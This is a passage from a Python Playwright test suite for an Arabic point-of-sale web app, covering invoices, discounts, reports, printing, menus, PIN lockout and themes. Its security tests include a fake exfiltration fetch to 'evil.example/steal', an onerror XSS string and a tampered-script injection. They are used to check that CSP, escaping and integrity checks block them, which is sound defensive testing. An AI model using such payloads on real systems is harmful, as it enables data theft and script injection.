    r = pg.evaluate("""async()=>{V.li=true;V.tab='pos';render(true);A.add({id:'a'});render(true);
      const chk=[...document.querySelectorAll('#main button')].find(b=>/F2/.test(b.textContent));
      const pay=[...document.querySelectorAll('#main button')].find(b=>/F2/.test(b.textContent));pay.click();await new Promise(r=>setTimeout(r,150));
      const m=document.getElementById('m').innerText;document.getElementById('m').style.display='none';
      put('invs','x9',{no:9,ts:Date.now(),lines:[{id:'a',q:1,p:15}],total:15,pay:{cash:15}});V.tab='inv';render(true);
      const del=document.querySelector('[data-a=invdel]'),col=del?getComputedStyle(del).color:'';
      document.getElementById('bkbar')&&document.getElementById('bkbar').remove();const w=innerWidth;Object.defineProperty(window,'innerWidth',{value:500,configurable:true});
      BK.autoBar&&BK.autoBar();const small=!!document.getElementById('bkbar');Object.defineProperty(window,'innerWidth',{value:w,configurable:true});
      return [/\\u00a0JD\\u2069$/.test(M(5)),M(5).startsWith('\\u2066'),/الدفع/.test(chk.textContent)&&!/Checkout/.test(chk.textContent),
        /طريقة الدفع/.test(m)&&/كاش/.test(m)&&/تأكيد/.test(m)&&!/Payment|Confirm|Cash/.test(m),col,small]}""")
    assert r == [True, True, True, True, 'rgb(220, 38, 38)', False], r

@test('الواجهة 2: الجوال بدون تمرير عرضي والاسم بسطر فوق (جنبه الحذف بس)، مقارنة اليوم مع نفس الساعة أمس، الزر الوحيد مش بعرض الشاشة، وما في أزرار بتبدأ بإيموجي')
def t_ui_more(pg):
    # v286: وقت ثابت (الظهر) — كان الاختبار يفشل بأول ساعة بعد نص الليل لأن «نفس الساعة أمس» بتطلع قبل يومين
    import datetime
    pg.clock.set_fixed_time(datetime.datetime.now(datetime.timezone.utc).strftime('%Y-%m-%dT12:00:00Z'))
    r = pg.evaluate("""async()=>{V.li=true;const now=Date.now();
      put('invs','y1',{no:1,ts:now-864e5-3600e3,lines:[{id:'a',q:1,p:10}],total:10,pay:{cash:10}});   // أمس قبل نفس الساعة
      put('invs','y2',{no:2,ts:now-864e5+3600e3,lines:[{id:'a',q:1,p:90}],total:90,pay:{cash:90}});   // أمس بعد نفس الساعة (ما بتنحسب)
      put('invs','t1',{no:3,ts:now-60e3,lines:[{id:'a',q:1,p:15}],total:15,pay:{cash:15}});
      V.tab='home';render(true);await new Promise(r=>setTimeout(r,50));const home=document.body.innerText;
      const EM=/^\\s*(\\p{Extended_Pictographic})/u,emo=[];
      for(const t of T){V.tab=t[0];try{render(true)}catch(x){}document.querySelectorAll('#main button,#main h3,#main h4').forEach(e=>{const tx=e.textContent.trim();if(EM.test(tx)&&tx.length>3)emo.push(t[0]+':'+tx.slice(0,20))})}
      /* v304: شاشة الجرد صار فيها شريط أزرار؛ بنفحص أول شاشة فيها زر وحيد */ let lone=null;for(const t of ['stock','box','imp','items','rep']){V.tab=t;render(true);lone=document.querySelector('#main .btns>button:only-child');if(lone)break};const wide=lone?lone.getBoundingClientRect().width>innerWidth*0.6:null;
      return [/▲\\s*50% عن نفس الوقت أمس/.test(home),emo,wide]}""")
    assert r == [True, [], False], r
    pg.set_viewport_size({'width': 390, 'height': 844})
    m = pg.evaluate("""async()=>{V.tab='pos';V.cart=[];A.add({id:'a'});A.add({id:'b'});render(true);await new Promise(r=>setTimeout(r,80));
      const ln=document.querySelector('.ln.lg'),nm=ln.querySelector('.nm').getBoundingClientRect(),row=ln.getBoundingClientRect();
      return [document.documentElement.scrollWidth<=innerWidth+1,nm.width>row.width*0.7 /* v371: زر الحذف (44) جنب الاسم */,getComputedStyle(document.querySelector('.lines .lh')).display]}""")
    assert m == [True, True, 'none'], m

@test('شاشة الفواتير: سبب القفل بينكتب صح (صندوق مغلق / ملغاة / أكثر من شهر)، وما في عدّاد «من» جنب الرقم')
def t_inv_lock_reason(pg):
    r = pg.evaluate("""()=>{V.li=true;const now=Date.now();
      D.shifts.s0={open:now-2*864e5,close:now-864e5,oa:0};
      put('invs','c1',{no:801,ts:now-1.3*864e5,sh:'s0',lines:[{id:'a',q:1,p:15}],total:15,pay:{cash:15}});   // صندوق مسكّر، عمرها يوم
      put('invs','o1',{no:802,ts:now-40*864e5,sh:'s0',lines:[{id:'a',q:1,p:15}],total:15,pay:{cash:15}});   // أكثر من شهر
      put('invs','v1',{no:803,ts:now-60e3,sh:'s1',lines:[],total:0,pay:{},void:now});                         // ملغاة
      A.ivbar({id:'sal'});render(true);const out=[];
      for(const no of ['801','802','803']){const q=document.getElementById('ivno');q.value=no;q.dispatchEvent(new KeyboardEvent('keydown',{key:'Enter',bubbles:true}));
        const h=document.querySelector('#ivf h3').innerText;out.push(h.replace(/\\s+/g,' ').trim())}
      return out}""")
    assert '#801' in r[0] and 'الصندوق مغلق — للعرض فقط' in r[0], r
    assert '#802' in r[1] and 'مضى عليها أكثر من شهر' in r[1], r
    assert '#803' in r[2] and 'ملغاة' in r[2], r
    assert not any(re.search(r'\d+ من \d+', x) for x in r), r

@test('الخصم: المجموع بيطلع بالضبط (3 قطع بـ 2.5 مع خصم 0.5 = 7.000 مش 7.002) وكمية القطع ما بتتغير')
def t_disc_exact(pg):
    r = pg.evaluate("""()=>{V.li=true;D.items.s={name:'جرابات',qty:20,price:2.5,cost:0.95,code:'S1',tag:9};const R=x=>Math.round(x*1000)/1000;const last=()=>Object.values(D.invs).pop();
      V.cart=[];A.add({id:'s'});A.add({id:'s'});A.add({id:'s'});V.disc={t:'v',v:0.5};A.commit({cash:7});const i1=last();
      V.cart=[];A.add({id:'a'});A.add({id:'s'});A.add({id:'s'});V.disc={t:'p',v:10};A.commit({cash:R((15+5)*0.9)});const i2=last();
      const sum=i=>R(i.lines.reduce((s,l)=>s+l.p*l.q,0)),qs=i=>i.lines.reduce((s,l)=>s+l.q,0);
      const rc=rcHtml(i1).replace(/<[^>]+>/g,' ').replace(/\\s+/g,' ');
      return [i1.total,sum(i1),qs(i1),i2.total,sum(i2),qs(i2),D.items.s.qty,/Sub Total 7\\.500/.test(rc)&&/Discount -0\\.500/.test(rc)]}""")
    #  الأولى: 7 بالضبط، الأسطر مجموعها 7، 3 قطع | الثانية (خصم 10%): 18 بالضبط، 3 قطع | المخزون نقص 5 قطع | الفاتورة المطبوعة فيها المجموع قبل الخصم والخصم
    assert r == [7, 7, 3, 18, 18, 3, 15, True], r

@test('الفواتير المستوردة من البرنامج القديم للعرض بس، حتى لو عمرها أقل من شهر، والسبب بينكتب صح')
def t_imp_lock(pg):
    r = pg.evaluate("""()=>{V.li=true;const now=Date.now();let msg='';const ot=toast;toast=m=>{msg=m};
      put('invs','im1',{no:701,ts:now-10*864e5,imp:1,lines:[{id:'a',q:1,p:15}],total:15,pay:{cash:15}});
      put('invs','nw1',{no:702,ts:now-60e3,sh:'s1',lines:[{id:'a',q:1,p:15}],total:15,pay:{cash:15}});
      const a=canEd(D.invs.im1),b=canEd(D.invs.nw1);A.iedit({id:'im1'});const m1=msg;
      A.ivbar({id:'sal'});render(true);const q=document.getElementById('ivno');q.value='701';q.dispatchEvent(new KeyboardEvent('keydown',{key:'Enter',bubbles:true}));
      const h=document.querySelector('#ivf h3').innerText;toast=ot;
      return [a,b,/مستوردة من البرنامج القديم/.test(m1),/مستوردة من البرنامج القديم — للعرض فقط/.test(h)]}""")
    assert r == [False, True, True, True], r

@test('التقارير: الخصومات بتنحسب صح لما الخصم موزّع على الأسطر (الحقل disc صفر) وللفواتير القديمة اللي فيها disc')
def t_disc_report(pg):
    r = pg.evaluate("""()=>{V.li=true;D.items.s={name:'جرابات',qty:20,price:2.5,cost:0.95,code:'S1',tag:9};const R=x=>Math.round(x*1000)/1000;
      V.cart=[];A.add({id:'s'});A.add({id:'s'});A.add({id:'s'});V.disc={t:'v',v:0.5};A.commit({cash:7});            // خصم موزّع: disc=0 و p0=2.5
      put('invs','od1',{no:950,ts:Date.now()-60e3,sh:'s1',lines:[{id:'a',q:1,p:15}],disc:3,total:12,pay:{cash:12}});   // خصم قديم بالحقل disc
      const d0=new Date();d0.setHours(0,0,0,0);const g=accCalc(d0.getTime(),d0.getTime()+864e5);
      return [R(g.disc),invDisc(Object.values(D.invs).find(i=>i.no!=950&&!i.ret&&i.total==7))]}""")
    assert r == [3.5, 0.5], r

@test('حركة المادة: لوحة جانبية فيها بحث عن المادة وبحث عن المجموعة، والمجموعة بتجمع مشتريات ومبيعات ومرتجعات كل موادها')
def t_grp_move(pg):
    r = pg.evaluate("""()=>{V.li=true;const t0=Date.now()-3600e3;
      D.meta.grp={g1:{name:'قميص',code:'1'},g2:{name:'بنطلون',code:'2'}};
      for(const k of Object.keys(D.cats))delete D.cats[k];Object.assign(D.cats,{c1:{name:'قميص رسمي',grp:'g1'},c2:{name:'قميص كاجوال',grp:'g1'},c3:{name:'جينز',grp:'g2'}});
      for(const k of Object.keys(D.items))delete D.items[k];Object.assign(D.items,{a:{name:'قميص أبيض',cat:'c1',qty:7},b:{name:'قميص كاروه',cat:'c2',qty:3},x:{name:'جينز أزرق',cat:'c3',qty:50}});
      Object.assign(D.purchases,{p1:{no:1,ts:t0,lines:[{id:'a',q:10,p:5},{id:'b',q:4,p:6},{id:'x',q:50,p:9}]}});
      Object.assign(D.invs,{i1:{no:1,ts:t0+60e3,lines:[{id:'a',q:4,p:10},{id:'b',q:2,p:12},{id:'x',q:3,p:20}],total:84},
              i2:{no:2,ts:t0+120e3,ret:true,lines:[{id:'a',q:1,p:10},{id:'b',q:1,p:12}],total:22}});
      V.tab='rep';V.rv='mat';V.mv=null;V.mvg='';V.rf=dkey(t0);V.rt=tdy();render(true);  // v319: الفترة ما عاد إلها قيمة افتراضية
      const sel=document.querySelector('.mvside #mvg'),side=document.querySelector('.mvside');
      const labels=[...side.querySelectorAll('.mvh')].map(l=>l.textContent.trim());
      const pick=v=>{const s=document.querySelector('#mvg');s.value=v;s.dispatchEvent(new Event('input',{bubbles:true}));return [...document.querySelectorAll('#mr .mvb b')].map(b=>b.textContent.trim())};
      const box=pick('g:g1');const rows=document.querySelectorAll('#mr tbody tr').length;const cbox=pick('c:c2');
      return {labels,box,rows,cbox,opt:[...document.querySelectorAll('#mvg option')].map(o=>o.textContent)}}""")
    assert 'بحث عن المادة' in r['labels'] and 'بحث عن المجموعة' in r['labels'], r
    assert [o.strip() for o in r['opt']] == ['— اختر المجموعة أو الصنف —', 'كل قميص', 'قميص رسمي', 'قميص كاجوال', 'كل بنطلون', 'جينز'], r
    # البداية 0، مشتريات 14، مبيعات 6، مرتجعات 2، الصافي 10، المخزون الحالي 10 — الجينز مش محسوب
    assert r['box'] == ['0', '14', '6', '2', '10', '10'], r
    assert r['rows'] == 3, r
    # صنف لحاله (قميص كاجوال): اشترينا 4، بعنا 2، رجع 1، صافي 3
    assert r['cbox'] == ['0', '4', '2', '1', '3', '3'], r
    vp = pg.viewport_size; pg.set_viewport_size({'width': 390, 'height': 844}); pg.wait_for_timeout(200)
    w = pg.evaluate("()=>document.documentElement.scrollWidth"); pg.set_viewport_size(vp)
    assert w <= 392, ('الشاشة أعرض من الموبايل', w)

@test('اسم البرنامج POS: تحت الأيقونة، وبعنوان الصفحة، وبشاشة الدخول (وعلامة ملفات النسخ ما تغيّرت)')
def t_app_name(pg):
    man = json.loads((HTML.parent / 'manifest.webmanifest').read_text(encoding='utf-8'))
    assert man['name'] == 'POS' and man['short_name'] == 'POS', man
    r = pg.evaluate("""()=>[document.title,(()=>{D.staff={u1:{name:'أحمد',pin:'x'}};V.li=false;try{render(true)}catch(x){}const k=document.querySelector('.kl');return k?k.textContent:''})()]""")
    assert r[0] == 'POS', r
    assert '<meta name="apple-mobile-web-app-title" content="POS">' in HTML.read_text(encoding='utf-8')
    assert 'POS BY IYAD' not in r[1], r
    assert "app: 'POS BY IYAD'" in (HTML.parent / 'js-04-save.js').read_text(encoding='utf-8')

@test('ما في ملفات كود ميتة: كل ملف .js بمجلد البرنامج يا بـ modules.txt يا هو sw.js')
def t_no_dead_files(pg):
    mods = {l.strip() for l in (HTML.parent / 'modules.txt').read_text(encoding='utf-8').split('\n') if l.strip()}
    dead = sorted(f.name for f in HTML.parent.glob('*.js') if f.name not in mods and f.name != 'sw.js')
    assert dead == [], ('ملفات ما حدا بيحمّلها', dead)

@test('حماية خلط النسخ: صفحة قديمة + قائمة ملفات جديدة = إعادة تحميل مرة وحدة بس')
def t_modfix(pg):
    mods = (HTML.parent / 'modules.txt').read_text(encoding='utf-8')
    r = pg.evaluate("""async(mods)=>{let n=0;const rl=()=>{n++};sessionStorage.removeItem('modfix');const q0=__errLog.Q.length;
      const a=await __modCheck(mods,rl);const b=await __modCheck(mods+'\\njs-99-new.js',rl);const c=await __modCheck(mods+'\\njs-99-new.js',rl);
      const logged=__errLog.Q.slice(q0).map(o=>o.msg.split(':')[0]);__errLog.Q.length=q0;const d=await __modCheck(mods,rl);
      const e=await __modCheck('<html>…</html>',rl);return [a,b,c,d,e,n,logged,sessionStorage.getItem('modfix')]}""", mods)
    assert r == ['ok', 'reload', 'skip', 'ok', 'ok', 1, ['mixed files'], None], r

@test('زر الطباعة بشاشة البيع: السلة الفاضية ما بتطبع آخر فاتورة، والسلة المليانة بتنحفظ أول (دفع) وبعدين بتنطبع الفاتورة المحفوظة؛ الإلغاء ما بيطبع إشي')
def t_prt_cart(pg):
    r = pg.evaluate("""()=>{V.li=true;V.tab='pos';render(true);const P=[],T=[];const op=printInv,ot=toast;printInv=o=>P.push(o);toast=m=>T.push(m);
      A.add({id:'a'});A.commit({cash:15});V.cart=[];V.pe=null;
      A.prt();const empty=[P.length,T.length];const n0=Object.keys(D.invs).length;
      A.add({id:'a'});A.add({id:'b'});A.prt();const pay=[P.length,!!V.pt,$('#m').style.display];
      $('#no').click();const cancel=[P.length,Object.keys(D.invs).length-n0,V.cart.length];
      A.prt();A.ptsel('visa');$('#sk').click();const o=P[0]||{};
      const ok=[P.length,o===D.invs[V.last],o.lines&&o.lines.length,o.total,o.pay&&o.pay.visa,Object.keys(D.invs).length-n0,V.cart.length];
      A.add({id:'a'});A.save();A.ptsel('cash');$('#sk').click();const plain=[P.length,V.cart.length];
      printInv=op;toast=ot;return {empty,pay,cancel,ok,plain}}""")
    assert r == {'empty': [0, 1], 'pay': [0, True, 'flex'], 'cancel': [0, 0, 2],
                 'ok': [1, True, 2, 17.334, 17.334, 1, 0], 'plain': [1, 0]}, r

@test('الطباعة من فاتورة سابقة تعدّلت: ما بتطبع النسخة القديمة، بتحفظ التعديل أول وبعدين بتطبع الفاتورة المعدّلة')
def t_prt_edited(pg):
    r = pg.evaluate("""()=>{V.li=true;V.tab='pos';render(true);const P=[];const op=printInv;printInv=o=>P.push(o);
      A.add({id:'a'});A.commit({cash:15});const id=V.last,n0=Object.keys(D.invs).length;
      A.pinv();A.add({id:'b'});A.prt();const ed=[P.length,!!V.pt];
      A.ptsel('cash');$('#sk').click();const o=P[0]||{};
      const after=[P.length,o===D.invs[id],o.lines&&o.lines.length,o.total,V.pe,Object.keys(D.invs).length-n0];
      printInv=op;V.pe=null;V.cart=[];return {ed,after}}""")
    assert r == {'ed': [0, True], 'after': [1, True, 2, 17.334, None, 0]}, r

@test('الطباعة من فاتورة سابقة: زر "فاتورة سابقة" ثم طباعة بيطبع نفس الفاتورة، وما في أي سؤال بعد البيع')
def t_prev_print(pg):
    r = pg.evaluate("""()=>{V.li=true;V.tab='pos';render(true);const P=[];const op=printInv;printInv=o=>P.push(o.no);
      A.add({id:'a'});A.commit({cash:15});const asked=$('#m').style.display=='flex';const no=D.invs[V.last].no;
      A.pinv();A.prt();printInv=op;V.pe=null;V.cart=[];return [asked,P.join()==String(no),P.length]}""")
    assert r == [False, True, 1], r

@test('المكتبات من lib/ جوّا البرنامج، وإذا الملف ناقص أو متلاعب فيه بيرجع للإنترنت بنفس البصمة')
def t_libs(pg):
    import threading, functools, http.server
    H = functools.partial(http.server.SimpleHTTPRequestHandler, directory=str(HTML.parent))
    class Q(H.func):
        def log_message(self, *a): pass
    srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), functools.partial(Q, directory=str(HTML.parent)))
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f'http://localhost:{srv.server_address[1]}/'  # مش 127.0.0.1: هاد عنوان نسخة الوندز المحلية (LOCAL)
    SB = (HTML.parent / 'lib' / 'supabase.min.js').read_bytes()
    out = {}
    try:
        for mode in ('local', 'missing', 'tampered'):
            c2 = pg.context.browser.new_context(service_workers='block'); p2 = c2.new_page(); seen = []  # بدون service worker: كل طلب بيوصل للـ route
            def mk(mode, seen):  # (Playwright بيبعت وسيط ثاني للدالة إذا إلها وسيطين، فبنستعمل دالة بترجّع دالة)
             def route(r):
                 u = r.request.url
                 if 'cdn.jsdelivr.net' in u and 'supabase' in u: seen.append('cdn'); return r.fulfill(status=200, body=SB, headers={'content-type': 'application/javascript', 'access-control-allow-origin': '*'})
                 if u.endswith('lib/supabase.min.js'):
                     seen.append('lib')
                     if mode == 'missing': return r.fulfill(status=404, body='')
                     if mode == 'tampered': return r.fulfill(status=200, body=SB + b'\n;window.__hacked=1', headers={'content-type': 'application/javascript'})
                 if u.startswith(base) or u.startswith('file:'): return r.continue_()
                 return r.abort()
             return route
            p2.route('**/*', mk(mode, seen))
            p2.goto(base + 'sales.html'); p2.wait_for_timeout(2000)
            r = p2.evaluate("""async()=>{try{await sbLib();return [typeof supabase.createClient, !!window.__hacked]}catch(e){return ['ERR '+e.message]}}""")
            out[mode] = [r, seen[:]]
            c2.close()
        c3 = pg.context.browser.new_context(service_workers='block'); p3 = c3.new_page()
        p3.route('**/*', lambda r: r.continue_() if r.request.url.startswith(base) else r.abort())
        p3.goto(base + 'sales.html'); p3.wait_for_timeout(1500)
        out['zxing'] = p3.evaluate("async()=>{await scLoadZX();return typeof ZXing.BrowserMultiFormatReader+'|'+typeof ZXing.MultiFormatReader}")
        c3.close()
    finally:
        srv.shutdown()
    assert out['local'] == [['function', False], ['lib']], out
    assert out['missing'] == [['function', False], ['lib', 'cdn']], out
    assert out['tampered'] == [['function', False], ['lib', 'cdn']], out
    assert out['zxing'].startswith('function') or out['zxing'].endswith('function'), out

@test('التحميل من السحابة على صفحات (range) لازم يكون بترتيب ثابت (order id) — وإلا بتضيع فواتير')
def t_paged_order(pg):
    import re
    mods = [l.strip() for l in (HTML.parent / 'modules.txt').read_text(encoding='utf-8').split('\n') if l.strip().endswith('.js')]
    bad, n = [], 0
    for f in mods:
        src = (HTML.parent / f).read_text(encoding='utf-8')
        for m in re.finditer(r'\.range\(', src):
            n += 1
            chain = src[max(0, m.start() - 400):m.start()]
            chain = chain[chain.rfind('.from('):]  # من أول الاستعلام لحد range
            if ".order('id')" not in chain: bad.append(f + ':' + str(src[:m.start()].count('\n') + 1))
    assert n >= 3 and not bad, ('range بدون order(id)', bad, n)

@test('صوت البيع: بعد إتمام البيع بيشغّل shopify-sales.mp3، وإذا الصوت فشل البيع بيكمّل')
def t_sale_sound(pg):
    mp3 = (HTML.parent / 'shopify-sales.mp3').read_bytes()
    assert mp3[:3] == b'ID3' or mp3[:2] == b'\xff\xfb', 'shopify-sales.mp3 مش ملف صوت'
    assert "'./shopify-sales.mp3'" in (HTML.parent / 'sw.js').read_text(encoding='utf-8'), 'الصوت مش محفوظ للعمل بدون نت'
    r = pg.evaluate("""async()=>{V.li=true;const played=[];const OA=window.Audio;
      window.Audio=function(src){this.src=src;this.play=()=>{played.push([src,this.volume]);return Promise.reject(new Error('blocked'))}};
      const n0=Object.keys(D.invs).length;A.add({id:'a'});A.commit({cash:15});await new Promise(r=>setTimeout(r,50));
      window.Audio=OA;return [played,Object.keys(D.invs).length-n0]}""")
    assert r == [[['./shopify-sales.mp3', 0.7]], 1], r

@test('الإعدادات بدون الشريط القديم: صفحة الإعدادات فيها الرسائل والحالة، والأوامر من القائمة الجانبية بتفتح شاشتها')
def t_settings_noribbon(pg):
    r = pg.evaluate("""()=>{V.li=true;A.tab({id:'set'});render(true);const q=s=>document.querySelector(s);const out=[];
      out.push(!!q('#main .rbw,#main .rbi,#main .rbt'),!!q('#main .rbp'),typeof window.rbHead);
      /* v359: شاشات الأقسام مخفية بالقائمة (بتطلع بالبحث)، والمعلّم زر القسم */
      q('#snv .snv-i[data-id="=sal"]').click();out.push(V.tab,V.F&&V.F.k,!!q('#main .rbw'),q('#snv .snv-i.cur').dataset.id);
      q('#snv .snv-i[data-id="@kpipg"]').click();out.push(V.tab,V.sv,q('#snv .snv-i.cur').dataset.id);
      q('#snv .snv-i[data-id=pos]').click();out.push(V.tab,V.rbon);return out}""")
    assert r == [False, True, 'undefined', 'ivf', 'sal', False, '^sales', 'set', 'kpi', '^rep', 'pos', False], r

@test('القائمة الجانبية بتضل مفتوحة لما تختار منها، والشاشة بتتغيّر تحتها بدون ما القائمة تنبني من جديد أو يرجع التمرير لفوق')
def t_snv_stay(pg):
    pg.set_viewport_size({'width': 1366, 'height': 450})
    pg.mouse.move(1250, 300)  # الماوس فوق القائمة (زي الاستعمال الحقيقي)، عشان ما تتسكّر لأنه طلع منها
    r = pg.evaluate("""async()=>{const w=ms=>new Promise(r=>setTimeout(r,ms));V.li=true;localStorage.setItem('snv','');A.tab({id:'home'});render(true);
      const q=s=>document.querySelector(s);snSet(true,1);await w(50);const pn=q('#snv .snv-panel'),L=q('#snv .snv-list');L.scrollTop=200;const y=L.scrollTop;
      const out=[q('#snv').classList.contains('hov'),getComputedStyle(q('#snv .snv-scrim')).pointerEvents];
      for(const k of ['^sales','inv','^stock','^rep']){q('#snv .snv-i[data-id="'+k+'"]').click();await w(30)}
      out.push(q('#snv').classList.contains('open'),q('#snv .snv-panel')===pn,q('#snv .snv-list').scrollTop==y&&y>0,q('#snv .snv-i.cur').dataset.id,document.querySelectorAll('#snv .cur').length,localStorage.getItem('snv'));
      snSet(false,1);A.snt();await w(50);out.push(q('#snv').classList.contains('hov'),localStorage.getItem('snv'),document.documentElement.classList.contains('snpin'));
      q('#snv .snv-i[data-a=sngo][data-id=rep]').click();out.push(q('#snv').classList.contains('open'),V.tab);A.snc();out.push(document.documentElement.classList.contains('snpin'));return out}""")
    assert r == [True, 'none', True, True, True, '^rep', 2, '', False, '1', True, True, 'rep', False], r

@test('القائمة الجانبية بتنفتح لما يمرّ عليها الماوس وبتتسكّر لما يطلع منها (بدون ما تنحفظ مفتوحة)')
def t_snv_hover(pg):
    pg.set_viewport_size({'width': 1366, 'height': 800})
    pg.evaluate("()=>{V.li=true;localStorage.setItem('snv','');A.tab({id:'home'});render(true)}"); pg.wait_for_timeout(300)
    pg.mouse.move(600, 400); pg.wait_for_timeout(100)
    bx = pg.query_selector('#snv .snv-rail').bounding_box()
    pg.mouse.move(bx['x'] + 30, bx['y'] + 200, steps=4); pg.wait_for_timeout(500)
    a = pg.evaluate("()=>[document.querySelector('#snv').classList.contains('open'),document.querySelector('#snv').classList.contains('hov'),localStorage.getItem('snv')]")
    pb = pg.query_selector('#snv .snv-panel').bounding_box()
    pg.mouse.move(pb['x'] + 150, pb['y'] + 300, steps=4); pg.wait_for_timeout(400)
    b = pg.evaluate("()=>document.querySelector('#snv').classList.contains('open')")
    pg.mouse.move(600, 400, steps=4); pg.wait_for_timeout(600)
    c = pg.evaluate("()=>[document.querySelector('#snv').classList.contains('open'),localStorage.getItem('snv')]")
    assert a == [True, True, ''] and b and c == [False, ''], (a, b, c)

@test('القائمة الجانبية حسب الدور: الكاشير بيشوف البيع والفواتير والصندوق والزبائن بس، والمدير بيشوف كل الأزرار بدون أي دخول ثاني (v314)')
def t_snv_basic(pg):
    r = pg.evaluate("""()=>{V.li=true;D.meta.staff={on:true,u:1,list:{m:{name:'إياد',role:'manager',h:'x',n:4,active:true},c:{name:'سامي',role:'cashier',h:'y',n:4,active:true}}};
      V.staff={id:'c',name:'سامي',role:'cashier'};A.tab({id:'home'});render(true);const ids=s=>[...document.querySelectorAll(s)].map(b=>b.dataset.id).join();
      const out=[ids('#snv .snv-i[data-a=sngo]')];A.tab({id:'rep'});out.push(V.tab);snGo('@pgset');out.push(V.tab);
      V.staff={id:'m',name:'إياد',role:'manager'};render(true);const n=document.querySelectorAll('#snv .snv-i[data-a=sngo]').length;out.push(n>30,ids('#snv .snv-ri[data-id]'));
      A.tab({id:'rep'});out.push(V.tab);A.tab({id:'set'});out.push(V.tab,!!document.querySelector('#admu'));return out}""")
    assert r == ['home,pos,inv,gv,crd,^sales,^sys,box,cl,!lang,!keys', 'home', 'home', True, 'home,pos,inv,gv,crd,^sales,^stock,^rep,^sys', 'rep', 'set', False], r

@test('الرموز: 5 محاولات غلط = قفل، القفل بيضل بعد تحديث الصفحة، وكلمة سر الإعدادات القديمة بتفتح حساب المدير')
def t_pin_lock(pg):
    r = pg.evaluate("""async()=>{localStorage.removeItem('pinlock');const h=await pinHash('1234');const out=[];
      for(let i=0;i<4;i++)await pinTry('0000',h);out.push(!!pinLock());await pinTry('0000',h);out.push(/30 ثانية/.test(pinLock()));
      const s=JSON.parse(localStorage.getItem('pinlock'));s.u=Date.now()-1;localStorage.setItem('pinlock',JSON.stringify(s));out.push(pinLock());
      for(let i=0;i<5;i++)await pinTry('0000',h);out.push(/60 ثانية/.test(pinLock()));
      const x={h:await pinHash('1234'),h2:await pinHash('adm:secret1')};const sv=localStorage.getItem('pinlock');out.push(await pinTry('secret1',x),await pinTry('secret9',x));localStorage.setItem('pinlock',sv);
      return out}""")
    pg.reload(); pg.wait_for_timeout(2500)
    r += pg.evaluate("""async()=>{const lk=!!pinLock();const s=JSON.parse(localStorage.getItem('pinlock'));s.u=Date.now()-1;localStorage.setItem('pinlock',JSON.stringify(s));
      const h=await pinHash('1234');const ok=await pinTry('1234',h);return [lk,ok,localStorage.getItem('pinlock')]}""")
    assert r == [False, True, '', True, True, False, True, True, '{}'], r

@test('الحماية: CSP موجودة وبتمنع الاتصال بمواقع غريبة، والأسماء والأرقام بتنعرض كنص مش ككود')
def t_csp_escape(pg):
    r = pg.evaluate("""async()=>{const out=[];const m=document.querySelector('meta[http-equiv="Content-Security-Policy"]');
      out.push(!!m&&/connect-src [^;]*supabase\\.co/.test(m.content)&&/object-src 'none'/.test(m.content));
      let vio='';document.addEventListener('securitypolicyviolation',ev=>{vio=ev.violatedDirective},{once:true});
      try{await fetch('https://evil.example/steal')}catch(x){}await new Promise(r=>setTimeout(r,200));out.push(vio);
      out.push(e(`<a href='x' onclick="y">&`));
      window.__x=0;const p=pinVerify('رمز <img src=x onerror="window.__x=1">',{h:'zz',n:4});await new Promise(r=>setTimeout(r,300));
      const h3=document.querySelector('#pp h3');out.push(!!h3&&!h3.querySelector('img')&&h3.textContent.includes('<img'),window.__x);document.querySelector('#pp [data-k=cancel]').click();await p;
      put('clients','0791234567',{name:'سامي',phone:'0791234567',ts:Date.now()});V.li=true;
      const t=T.find(t=>/عملاء|clients|cust/.test(t[0]+t[1]));V.tab=t?t[0]:V.tab;render(true);
      const b=document.querySelector('[data-a=cldel]');out.push(b?b.getAttribute('data-id'):'no-btn');
      return out}""")
    assert r == [True, 'connect-src', '&lt;a href=&#39;x&#39; onclick=&quot;y&quot;&gt;&amp;', True, 0, '0791234567'], r

@test('التصميم: ثيمين بس (نهاري وليلي) من إعدادات الصفحة، الليموني أول لون، واللون ما بيغيّر التصميم المختار، والزجاج القديم صار نهاري')
def t_look(pg):
    r = pg.evaluate("""async()=>{V.li=true;A.tab({id:'set'});V.sv='page';render(true);const q=s=>document.querySelector(s);const out=[],vt=()=>new Promise(r=>setTimeout(r,900));
      const lum=c=>{let m=c.match(/[0-9.]+/g).map(Number);if(c.startsWith('color('))m=m.map(x=>x*255);return .299*m[0]+.587*m[1]+.114*m[2]};
      const cs=()=>[getComputedStyle(document.body).color,lum(getComputedStyle(document.documentElement).backgroundColor)>200?'light':'dark'];const ls=()=>[...document.querySelectorAll('.lkb')].map(b=>b.dataset.id+(b.classList.contains('on')?'*':'')).join();
      out.push(ls(),document.documentElement.dataset.look||'',...cs(),q('.acb').dataset.id);
      q('.lkb[data-id=dk]').click();await vt();render(true);out.push(UI().look,document.documentElement.dataset.look,...cs(),ls());
      A.acc({id:'#ff3b30'});render(true);out.push(UI().look,document.documentElement.dataset.look);
      q('.lkb[data-id=""]').click();await vt();render(true);out.push(UI().look,document.documentElement.dataset.look||'',ls());
      saveUI({look:'lg'});render(true);out.push(document.documentElement.dataset.look||'');return out}""")
    assert r == ['*,dk,sf,cl', '', 'rgb(13, 25, 30)', 'light', '#c8e65a', 'dk', 'dk', 'rgb(238, 243, 241)', 'dark', ',dk*,sf,cl', 'dk', 'dk', '', '', '*,dk,sf,cl', ''], r

@test('البحث بشاشة البيع: F4 بيعرض المجموعات، بتدخل على المجموعة وبتدوّر جوّاها (والأصناف كأزرار)، وEsc بيرجع للمجموعات')
def t_browse_groups(pg):
    r = pg.evaluate("""()=>{V.li=true;D.meta.neg=null;D.meta.grp={g1:{name:'رسمي',code:'R'},g2:{name:'كاجوال'}};
      D.cats.c1={name:'قمصان',grp:'g1'};D.cats.c2={name:'بناطيل',grp:'g1'};D.cats.c3={name:'هوديات',grp:'g2'};
      D.items.a.cat='c1';D.items.b.cat='c2';D.items.z.cat='c3';D.items.x={name:'حزام',qty:3,price:4,code:'X1'};
      A.tab({id:'pos'});const q=s=>document.querySelector(s),qs=s=>[...document.querySelectorAll(s)],out=[];
      const key=k=>q('#q').dispatchEvent(new KeyboardEvent('keydown',{key:k,bubbles:true}));
      const typ=v=>{q('#q').value=v;q('#q').dispatchEvent(new Event('input',{bubbles:true}))};
      const rows=()=>qs('#pt .irow:not(.spgi) .ftx b').map(b=>b.textContent).join();
      document.dispatchEvent(new KeyboardEvent('keydown',{key:'F4',bubbles:true}));
      out.push(qs('#pt .spgi').map(b=>b.querySelector('b').textContent+':'+b.querySelector('small').textContent).join());
